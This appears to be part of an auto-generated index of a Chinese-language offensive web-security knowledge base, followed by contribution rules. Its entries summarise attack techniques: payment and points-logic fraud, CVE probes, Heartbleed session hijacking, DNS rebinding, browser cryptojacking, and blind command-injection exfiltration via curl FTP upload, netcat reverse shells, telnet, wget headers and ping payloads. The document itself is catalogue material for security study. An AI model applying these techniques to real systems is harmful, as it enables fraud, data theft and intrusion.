| [某 Java 论坛系统积分兑换逻辑漏洞：SpringMVC 直接绑定 creditOut/miniBalance 参与校验，负值+极小阈值令 user.getPoint()-creditOut>miniBalance 恒真，GET/POST 均可改积分](web-generic-points-exchange-creditout-minibalance-parameter-tamper.md) | verified | medium | 2026-12-22 |
| [某在线 Markdown 书籍编译云的符号链接 .md 任意文件读取（CVE-2017-15688）：仓库内 ln -s 目标文件并登记进 SUMMARY.md，云端编译把构建环境文件渲染成公网页面](web-generic-symlink-markdown-book-service-arbitrary-file-read.md) | verified | high | 2026-12-22 |
| [某网络空间测绘/搜索平台 vuln: 语法按 CVE 批量圈定心脏滴血（CVE-2014-0160）资产并批量利用：导出 IP 列表 → 批量内存泄露 → 从泄露内存提取会话 Cookie → 替换 Cookie 绕过管理员登录](web-generic-heartbleed-cve-2014-0160-vuln-filter-batch-cookie-session-hijack.md) | verified | medium | 2026-12-21 |
| [某防火墙管理界面 CVE-2017-15944 未授权 RCE 探测 POC：同一 session 先访问 /php/utils/debug.php，再向 /esp/cms_changeDeviceContext.esp 的 device 参数注入 aaaaa:a'"...，回访 debug.php 响应含 Debug Console 即判定](web-generic-firewall-cve-2017-15944-cms-changedevicecontext-device-probe.md) | verified | medium | 2026-12-21 |
| [注销-重注册循环复用新人权益：物理删除用户数据导致营销风控历史丢失](web-generic-account-deletion-new-user-benefit-reuse.md) | verified | medium | 2026-11-06 |
| [浏览器 DNS 重绑定绕过同源策略打内网：短 TTL/多 A 记录先公网后内网解析，交互式重绑定用洪水子域清空浏览器 DNS 缓存后经 WebSocket 下发 XHR 指令，HTTP DoS 可逼浏览器放弃 pinned IP 重解析](web-generic-dns-rebinding-sop-bypass-interactive-cache-flood-websocket.md) | verified | medium | 2026-12-15 |
| [浏览器 WebAssembly 挖矿（cryptojacking）：JS 探测 Wasm 支持后下发 .wasm 矿机、不支持回退 JS 矿工，编译型二进制绕过字符串检测](web-generic-wasm-browser-cryptojacking-js-probe-fallback.md) | verified | medium | 2026-12-20 |
| [浏览器扩展内容脚本未校验来源：网页用 window.postMessage 伪造消息驱动扩展特权逻辑](web-generic-browser-extension-postmessage-forged-message.md) | verified | medium | 2026-11-15 |
| [浏览器无存储保存 JSON：UTF-8 字节整字节写入 canvas ImageData 的 RGB、alpha 置 255 防 RGB 受损，首像素红通道存方阵边长，256×256 画布 toDataURL 经 <a download> 存 PNG（移动 Safari 忽略 download 时改展示图片）](web-generic-canvas-png-pixel-container-json-encode-save.md) | verified | high | 2026-12-20 |
| [游戏/积分接口信任客户端上报分数：直接调用接口伪造满分领取奖励](web-generic-client-side-score-trust.md) | verified | high | 2026-11-05 |
| [瑞数动态防护下的隐藏 API 直连：从混淆业务 JS 提取接口，控制台 XMLHttpRequest 带 Bearer 绕过页面防护](web-generic-rs-hidden-api-direct-xhr-bypass.md) | verified | medium | 2026-11-09 |
| [盲命令执行走 FTP 通道外带文件：curl -T <file> ftp://<host> --user <user>:<pass> 以 STOR 把整个文件上传到攻击者 FTP 服务器](web-generic-command-injection-blind-exfil-curl-t-ftp-upload.md) | verified | medium | 2026-12-20 |
| [盲命令注入测试 payload 的组合枚举：前缀 + 引号闭合（" / ' / 空）+ 命令分隔符（; | & 反引号 $() %0a）+ 带外命令（ping/dig/wget）+ 分隔符（空格/Tab/${IFS}）+ 编号 DNS/HTTP 带外标记](web-generic-command-injection-test-payload-matrix-quote-close-separator-oob-token.md) | verified | medium | 2026-12-22 |
| [盲命令注入用 netcat 外带：靶机 nc -l -p < file 监听推送（Windows type file | nc -L -p），并可 nc -e 反连 shell](web-generic-command-injection-blind-exfil-netcat.md) | verified | medium | 2026-12-17 |
| [盲命令注入用 ping -p 填充外带：xxd -p -c 16 把文件切成 hex 行，逐行 ping -p $line -c 1 塞进 ICMP 负载后抓包重组](web-generic-command-injection-blind-exfil-icmp-ping-p.md) | verified | medium | 2026-12-17 |
| [盲命令注入用 telnet 重定向外带：telnet 攻击者IP 端口 < 文件，把文件内容作为 TCP 数据发给监听端](web-generic-command-injection-blind-exfil-telnet.md) | verified | medium | 2026-12-17 |
| [盲命令注入用 wget 外带：--header="EVIL:$(cat file)" 请求头带内容（多行用 xargs echo -n），或 --post-data / --post-file 上传](web-generic-command-injection-blind-exfil-wget.md) | verified | medium | 2026-12-17 |
| [积分商城兑换下单直接信任客户端 goodsId 与抵扣积分：改商品编号用低积分换高价商品、改积分字段少扣积分](web-generic-points-mall-goodsid-points-parameter-tampering.md) | verified | medium | 2026-11-09 |
| [结算数量以浮点形式提交使订单金额计为 $0：零元购买高价值商品并触发数量阈值奖励](web-generic-checkout-float-quantity-zero-total.md) | verified | low | 2026-12-13 |
| [表情符号字典替换命令注入：输入被限制为“不含可打印 ASCII”，应用自己把 emoji 译成命令字符后 os.popen](web-generic-command-injection-emoji-dictionary-printable-filter-bypass.md) | verified | medium | 2026-12-13 |
| [被控站点主页挂马：注入 0x0 隐藏 iframe 与 document.write 外链脚本加载前端 JS 矿机，用访客算力挖矿](web-generic-site-hijack-hidden-iframe-js-cryptomining.md) | verified | medium | 2026-12-21 |
| [计算器服务把输入传给 GNU dc -e：dc 的 ! 命令直接执行 shell，算术接口变命令执行](web-generic-command-injection-dc-calculator-bang-shell-escape.md) | verified | high | 2026-12-13 |
| [订单更新接口批量分配 status/quantity：改状态免费拿货、改数量放大退款金额](web-generic-mass-assignment-order-status-quantity-refund.md) | verified | high | 2026-11-15 |
| [购买数量填超大整数触发金额计算溢出：以极少余额买下天价商品](web-generic-purchase-quantity-integer-overflow-price-wrap.md) | verified | medium | 2026-11-11 |
| [购物车接受负数量：负数商品抵消高价商品金额实现低价购买](web-generic-payment-negative-quantity-offset.md) | verified | high | 2026-11-05 |
| [购票业务整数截断：ticket_price 传 2^32（4294967296）被 num64_to_32 取低 32 位为 0，0 元买下 2000 价入场券；再批量注册小号拿 ticket 互相移除 100 个不重复机器人换 flag](web-generic-business-logic-ticket-price-2pow32-truncation-free-ticket.md) | verified | medium | 2026-12-16 |
| [资金平台提现限额二分法试探 + 批量审批提现：1,000 成功 → 50,000 单笔超额 → 20,000 收款日限额 → 10,000 成功 → 固定 10,000 循环，约 4 小时 253 次审批 154 笔成功，换同网段 IP 再发起第二轮](web-generic-payment-withdraw-limit-bisection-probe-batch-approval-cashout.md) | draft | high | 2026-12-25 |
| [跨站脚本包含最简形态：数据端点以 var data=... 顶层赋值返回 JS，攻击页 script 标签加载后直接读全局变量拿数据](web-generic-xssi-js-global-variable-script-include-read.md) | verified | medium | 2026-12-22 |
| [转账二维码 amount 改为负数绕过余额校验：发送方余额反向增加、收款方余额变负](web-generic-payment-transfer-negative-amount-balance-check-bypass.md) | verified | high | 2026-12-14 |
| [转账金额小于最小记账单位（1e-8）时舍入不一致：扣款方截断为 0、入账方进位 1 单位凭空增发余额，自转账（source=target）同样成立](web-generic-business-logic-subunit-transfer-rounding-debit-credit-mismatch.md) | verified | high | 2026-12-20 |
| [邮件子域劫持：目标子域邮件由未认领的邮件服务（SendGrid）接收，攻击者声明该域名并配置入站解析 Webhook 即可读取发往该子域的邮件](web-generic-subdomain-takeover-email-interception-inbound-parse.md) | verified | medium | 2026-12-20 |
| [针对 iOS 的恶意落地页网页挖矿：document.writeln 注入 CoinHive.Anonymous 矿工，空白页背后 CPU 飙到 90%](web-generic-ios-landing-page-coinhive-browser-mining.md) | verified | high | 2026-12-20 |
| [链式 JSONP 劫持：首个回调遍历响应数组取 ID，动态插入第二个 JSONP 的 script 请求按 ID 拉取详情](web-generic-jsonp-chained-callback-array-script-injection.md) | verified | medium | 2026-12-21 |
| [限购数量只在前端校验：抓包把数量改成超过上限的值，服务端照单全收，实现超限购买/囤货](web-generic-purchase-quantity-limit-client-side-only-bypass.md) | verified | medium | 2026-11-09 |
<!-- AUTO-INDEX:END -->

## 新增规范

- 一张卡只描述一个场景/技巧，文件名使用英文 kebab-case。
- frontmatter 必填字段见 `PLAN.md` 第 6 节。
- 新增前必须运行 `python tools/kb.py dedup --draft <file>`。
- 写完后运行 `python tools/kb.py validate`。
